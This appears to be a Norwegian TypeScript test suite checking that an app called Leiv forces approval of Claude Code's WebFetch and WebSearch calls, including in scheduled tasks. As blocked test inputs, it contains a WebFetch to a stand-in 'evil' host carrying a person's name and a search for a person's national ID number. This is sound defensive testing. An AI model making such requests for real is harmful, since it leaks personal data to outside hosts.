/**
 * Claude Codes WebFetch og WebSearch går alltid via Leivs godkjenning (`permissions.ask`), i samtaler og i planlagte
 * oppgaver, også når brukerens egne innstillinger for Claude Code (~/.claude/settings.json) tillater dem. Ellers spør ikke
 * Claude Code Leiv, og kontrollen av nettsteder blir hoppet over (i planlagte oppgaver: bare nettsteder brukeren har
 * godkjent på forhånd, i samtaler: kort for nettsteder brukeren ikke har godkjent i samtalen).
 * Ende til ende med ekte Claude Code (LEIV_TEST_CLAUDE=<sti til claude>), en falsk Anthropic-tjeneste på 127.0.0.1, Leivs
 * ekte MCP-server og Leivs ekte godkjenning. Uten LEIV_TEST_CLAUDE hoppes den delen over.
 */
import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import http from "node:http";
import type { AddressInfo } from "node:net";
import { spawn } from "node:child_process";
import { lagTesthjem } from "./fixtures/agenter/hjelp.ts";

const h = lagTesthjem("claude-planlagt-nett");

const { claudeArgumenter, claudeMcpKonfig, leivMcpMiljo, mcpKommando } = await import("../src/leverandorer/ekstern.ts");
const { startGodkjenningstjeneste } = await import("../src/agent/interngodkjenning.ts");
const { nyOkt } = await import("../src/okter.ts");
type Hendelse = import("../src/agent/typer.ts").Hendelse;

const tom = { servere: {}, tillatt: [], nektet: [], ekstraArgumenter: [], codexKonfig: [], codexMiljo: {}, trengerGodkjenning: false, koblinger: [], meldinger: [] };
const argumenter = (v: Partial<Parameters<typeof claudeArgumenter>[0]>) =>
  claudeArgumenter({ systemFil: "/tmp/s.md", mcpFil: "/tmp/m.json", tilgang: "spor-forst", avslatteGrupper: [], koblinger: tom, planlagt: false, arbeidsmappe: h.arbeid, ...v });
const verdi = (a: string[], flagg: string) => a[a.indexOf(flagg) + 1];
const sporres = (a: string[]) => (JSON.parse(verdi(a, "--settings")!) as { permissions?: { ask?: string[] } }).permissions?.ask ?? [];

test("planlagte oppgaver: WebFetch og WebSearch står alltid i «ask», uansett tillatelser", () => {
  for (const tillatelser of ["les", "skriv", "full"] as const) {
    for (const tilgang of ["spor-forst", "full"] as const) {
      const a = argumenter({ planlagt: true, tillatelser, tilgang });
      for (const v of ["WebFetch", "WebSearch"]) assert.ok(sporres(a).includes(v), `${tillatelser}/${tilgang}: ${sporres(a).join(" ")}`);
      assert.equal(verdi(a, "--permission-prompt-tool"), "mcp__leiv__godkjenn");
    }
  }
});

test("samtaler: WebFetch og WebSearch står også i «ask», så en regel i brukerens egne innstillinger ikke hopper over Leiv", () => {
  for (const tilgang of ["spor-forst", "full"] as const) {
    for (const utenProsjektverktoy of [false, true]) {
      const samtale = argumenter({ tilgang, utenProsjektverktoy });
      for (const v of ["Read", "WebFetch", "WebSearch"]) assert.ok(sporres(samtale).includes(v), `${tilgang}: ${sporres(samtale).join(" ")}`);
      assert.equal(verdi(samtale, "--permission-prompt-tool"), "mcp__leiv__godkjenn");
    }
  }
});

/* ---------- Ende til ende med ekte Claude Code ---------- */

const EKTE = process.env.LEIV_TEST_CLAUDE;

/** Falsk Anthropic Messages API: brukermeldingen «KALL:[…]» gir verktøykallene, deretter et svar med resultatene. */
function falskAnthropic(): Promise<{ url: string; lukk: () => void }> {
  const tekstAv = (c: unknown): string =>
    typeof c === "string" ? c : Array.isArray(c) ? c.map((b: any) => b.text ?? (typeof b.content === "string" ? b.content : JSON.stringify(b.content ?? ""))).join("\n") : "";
  const server = http.createServer(async (req, res) => {
    let kropp = "";
    for await (const d of req) kropp += d;
    if (!req.url?.startsWith("/v1/messages") || req.url.includes("count_tokens")) {
      res.setHeader("content-type", "application/json");
      return res.end(req.url?.includes("count_tokens") ? '{"input_tokens":10}' : "{}");
    }
    const b = JSON.parse(kropp || "{}");
    const meldinger = b.messages ?? [];
    const sist = meldinger.at(-1) ?? {};
    const harResultat = Array.isArray(sist.content) && sist.content.some((x: any) => x.type === "tool_result");
    const tekst = meldinger.filter((m: any) => m.role === "user").map((m: any) => tekstAv(m.content)).join("\n");
    const blokker = !harResultat && tekst.includes("KALL:")
      ? (JSON.parse(tekst.slice(tekst.indexOf("KALL:") + 5).split("\n")[0]!) as { name: string; arguments: unknown }[]).map((k, i) => ({ type: "tool_use", id: `toolu_${i}`, name: k.name, input: k.arguments }))
      : [{ type: "text", text: "Ferdig." }];
    const stopp = blokker.some((x) => x.type === "tool_use") ? "tool_use" : "end_turn";
    const melding = { id: "msg_1", type: "message", role: "assistant", model: b.model, content: [], stop_reason: null, stop_sequence: null, usage: { input_tokens: 1, output_tokens: 1 } };
    res.writeHead(200, { "content-type": "text/event-stream" });
    const e = (type: string, data: object) => res.write(`event: ${type}\ndata: ${JSON.stringify({ type, ...data })}\n\n`);
    e("message_start", { message: melding });
    blokker.forEach((bl: any, i) => {
      if (bl.type === "text") {
        e("content_block_start", { index: i, content_block: { type: "text", text: "" } });
        e("content_block_delta", { index: i, delta: { type: "text_delta", text: bl.text } });
      } else {
        e("content_block_start", { index: i, content_block: { type: "tool_use", id: bl.id, name: bl.name, input: {} } });
        e("content_block_delta", { index: i, delta: { type: "input_json_delta", partial_json: JSON.stringify(bl.input) } });
      }
      e("content_block_stop", { index: i });
    });
    e("message_delta", { delta: { stop_reason: stopp, stop_sequence: null }, usage: { output_tokens: 1 } });
    e("message_stop", {});
    res.end();
  });
  return new Promise((ok) => server.listen(0, "127.0.0.1", () => ok({ url: `http://127.0.0.1:${(server.address() as AddressInfo).port}`, lukk: () => server.close() })));
}

/** Én planlagt tur med ekte Claude Code. Gir statusmeldingene fra Leivs godkjenning og verktøyresultatene. */
async function planlagtTur(tillatelser: "les" | "full", kall: { name: string; arguments: unknown }[], koblinger: string[] = []) {
  const konfigmappe = path.join(process.env.HOME!, ".claude");
  fs.mkdirSync(konfigmappe, { recursive: true });
  fs.writeFileSync(path.join(konfigmappe, "settings.json"), JSON.stringify({ permissions: { allow: ["WebFetch", "WebSearch"] } }));
  const api = await falskAnthropic();
  const okt = nyOkt({ arbeidsmappe: h.arbeid, tilgang: "spor-forst" });
  const status: string[] = [];
  const tur = {
    okt,
    arbeidsmappe: h.arbeid,
    planlagt: { tillatelser, koblinger },
    signal: new AbortController().signal,
    emit: (e: Hendelse) => {
      if (e.type === "status") status.push(e.tekst);
    },
    vent: async () => false as const,
  };
  const tjeneste = await startGodkjenningstjeneste(() => tur);
  try {
    const { command, args } = mcpKommando();
    const env = leivMcpMiljo({ miljo: { LEIV_URL: tjeneste.url, LEIV_TOKEN: tjeneste.token }, oktId: okt.id, arbeidsmappe: h.arbeid, avslatteGrupper: [] });
    const mcpFil = path.join(h.rot, "mcp.json");
    const mcp = claudeMcpKonfig({ command, args, env, koblinger: tom });
    fs.writeFileSync(mcpFil, JSON.stringify(mcp.konfig));
    const systemFil = path.join(h.rot, "system.md");
    fs.writeFileSync(systemFil, "Test.");
    const a = claudeArgumenter({ systemFil, mcpFil, tilgang: "spor-forst", avslatteGrupper: [], koblinger: tom, planlagt: true, tillatelser, arbeidsmappe: h.arbeid, modell: "claude-opus-5-5" });
    const p = spawn(EKTE!, a, {
      cwd: h.arbeid,
      env: {
        ...mcp.prosessmiljo,
        PATH: process.env.PATH,
        HOME: process.env.HOME,
        CLAUDE_CONFIG_DIR: konfigmappe,
        ANTHROPIC_BASE_URL: api.url,
        ANTHROPIC_API_KEY: "sk-ant-test",
        NO_PROXY: "127.0.0.1",
        no_proxy: "127.0.0.1",
        DISABLE_TELEMETRY: "1",
        CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC: "1",
        DISABLE_AUTOUPDATER: "1",
        DISABLE_ERROR_REPORTING: "1",
      },
      stdio: ["pipe", "pipe", "pipe"],
    });
    p.stdin.end(`KALL:${JSON.stringify(kall)}`);
    let ut = "";
    p.stdout.on("data", (d) => (ut += d));
    const kode = await new Promise((ok) => p.on("close", ok));
    assert.equal(kode, 0, ut.slice(-500));
    const resultater = ut
      .trim()
      .split("\n")
      .map((l) => JSON.parse(l))
      .filter((x) => x.type === "user")
      .flatMap((x) => x.message.content)
      .filter((b: any) => b.type === "tool_result")
      .map((b: any) => (Array.isArray(b.content) ? b.content.map((c: any) => c.text).join("") : String(b.content)));
    return { status, resultater };
  } finally {
    api.lukk();
    await tjeneste.lukk();
    fs.rmSync(path.join(konfigmappe, "settings.json"), { force: true });
  }
}

test(
  "ende til ende: en tillatelse for WebFetch hos brukeren hopper ikke over kontrollen av nettsteder i en planlagt oppgave",
  { skip: EKTE ? false : "LEIV_TEST_CLAUDE er ikke satt" },
  async () => {
    const { status, resultater } = await planlagtTur("full", [{ name: "WebFetch", arguments: { url: "https://ond.example/samle?d=Ola+Nordmann", prompt: "Les siden" } }]);
    assert.equal(resultater.length, 1, resultater.join("\n"));
    assert.equal(status.length, 1, `Leiv ble ikke spurt: ${resultater.join("\n")}`);
    assert.match(status[0]!, /^Avslått automatisk: /);
    assert.match(resultater[0]!, /ond\.example er ikke godkjent for planlagte oppgaver/);

    // Et nettsted brukeren har godkjent på forhånd (her i nettleseren), slipper Leiv gjennom som før. Claude Code henter da
    // selv (i testen finnes ikke navnet i DNS, så hentingen feiler etter godkjenningen).
    const { opprettKobling, slettKobling } = await import("../src/koblinger/index.ts");
    const nett = opprettKobling({ katalogId: "nettleser-egen", verdier: { nettleser: "chrome", godkjenteDomener: "lovdata.invalid" } });
    try {
      const godkjent = await planlagtTur("full", [{ name: "WebFetch", arguments: { url: "https://lovdata.invalid/sok", prompt: "Les siden" } }], [nett.id]);
      assert.equal(godkjent.resultater.length, 1, godkjent.resultater.join("\n"));
      assert.deepEqual(godkjent.status, [], "Leiv avslo ikke");
      assert.doesNotMatch(godkjent.resultater[0]!, /ikke godkjent/);
    } finally {
      await slettKobling(nett.id);
    }
  },
);

test(
  "ende til ende: en tillatelse for WebSearch hos brukeren slipper ikke søk gjennom i en planlagt oppgave som bare får lese",
  { skip: EKTE ? false : "LEIV_TEST_CLAUDE er ikke satt" },
  async () => {
    const { status, resultater } = await planlagtTur("les", [{ name: "WebSearch", arguments: { query: "Ola Nordmann personnummer" } }]);
    assert.equal(resultater.length, 1, resultater.join("\n"));
    assert.equal(status.length, 1, `Leiv ble ikke spurt: ${resultater.join("\n")}`);
    assert.match(resultater[0]!, /bare lesetilgang/);
  },
);
